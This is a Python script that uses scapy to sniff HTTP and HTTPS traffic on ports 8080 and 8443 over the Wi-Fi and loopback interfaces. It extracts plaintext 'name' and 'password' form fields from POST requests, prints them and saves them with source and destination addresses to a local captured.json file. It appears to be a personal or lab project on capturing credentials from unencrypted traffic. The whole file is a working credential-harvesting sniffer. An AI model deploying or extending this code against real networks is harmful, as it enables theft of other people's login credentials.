#!/home/qn1/env/bin/python3
#/usr/bin/env python3
import json
import re
from datetime import datetime
from pathlib import Path

from scapy.all import IFACES, TCP, Raw, sniff

HTTP_PORT = 8080
HTTPS_PORT = 8443
PORTS = (HTTP_PORT, HTTPS_PORT)

BASE_DIR = Path(__file__).parent
CAPTURED_FILE = BASE_DIR / "data" / "captured.json"

# fallback index on windows. specific for every machine
# only used if find_wifi_interface() below can't auto-detect
# the Wi-Fi adapter by name. Get this from:
#  python -c "from scapy.all import IFACES; IFACES.show()" 
FALLBACK_IFACE_INDEX = 15 # depends on the machine ofc 

CRED_RE = re.compile(r"name=([^&\s]+)&password=([^&\s]+)")
# there could be an overflow later
_seen_packets = set()

def find_loopback_interface():
    for iface in IFACES.data.values():
        name = (getattr(iface, "name", "") or "").lower()
        label = str(iface).lower()
        if "loopback" in label or name == "lo":
            return iface
    return None

def find_wifi_interface():
    keywords = ("wi-fi", "wifi", "wireless", "wlan", "802.11")
    for iface in IFACES.data.values():
        name = (getattr(iface, "name", "") or "").lower()
        label = str(iface).lower()
        if any(k in label for k in keywords) or re.match(r"^wl", name):  
            return iface

    print("Could not auto-detect a Wi-Fi interface by name. Available interfaces:")
    IFACES.show()
    return IFACES.dev_from_index(FALLBACK_IFACE_INDEX)

# ./data/captured.json
def record_credential(name, password, src, dst):
    CAPTURED_FILE.parent.mkdir(exist_ok=True)
    items = json.loads(CAPTURED_FILE.read_text()) if CAPTURED_FILE.exists() else []
    items.append({
        "name": name,
        "password": password,
        "src": src,
        "dst": dst,
        "captured_at": datetime.now().isoformat(timespec="seconds"), # add mac address
    })
    CAPTURED_FILE.write_text(json.dumps(items, indent=2))

# looks like it doesnt work with https
# either way i need to obtain my blob
def is_form_traffic(text):
    return "POST /submit" in text or bool(CRED_RE.search(text))
    
def handle_packet(pkt):
    if not pkt.haslayer(TCP) or not pkt.haslayer(Raw):
        return
    if pkt[TCP].dport not in PORTS and pkt[TCP].sport not in PORTS:
        return

    key = (pkt[TCP].seq, pkt[TCP].sport, pkt[TCP].dport)
    if key in _seen_packets:
        return
    _seen_packets.add(key)

    is_https = HTTPS_PORT in (pkt[TCP].sport, pkt[TCP].dport)
    label = "HTTPS (encrypted)" if is_https else "HTTP"

    payload = bytes(pkt[Raw].load)
    try:
        text = payload.decode("utf-8", errors="replace")
    except Exception:
        return

    if not is_form_traffic(text):
        return

    print(f"\n--- [{label}] packet {pkt[TCP].sport} -> {pkt[TCP].dport}, {len(payload)} bytes ---")
    print(text)

    if is_https:
        print(f"{pkt[TCP].dport}")
        return

    match = CRED_RE.search(text)
    if match:
        name, password = match.groups()
        src = f"{pkt[0][1].src}:{pkt[TCP].sport}" if pkt.haslayer("IP") else str(pkt[TCP].sport)
        dst = f"{pkt[0][1].dst}:{pkt[TCP].dport}" if pkt.haslayer("IP") else str(pkt[TCP].dport)
        print(f">>> CREDENTIALS CAPTURED: name={name!r} password={password!r}")
        record_credential(name, password, src, dst)

# credentials are never cleared?
if __name__ == "__main__":
    wifi_iface = find_wifi_interface()
    loop_iface = find_loopback_interface()

    ifaces = [i for i in (wifi_iface, loop_iface) if i is not None]
    iface_info = ", ".join(f"{i.name} ({getattr(i, 'ip', 'no IP')})" for i in ifaces)
    port_filter = " or ".join(f"tcp port {p}" for p in PORTS)
    print(f"Sniffing {port_filter} on: {iface_info}")

    sniff(iface=ifaces, filter=port_filter, prn=handle_packet, store=False)
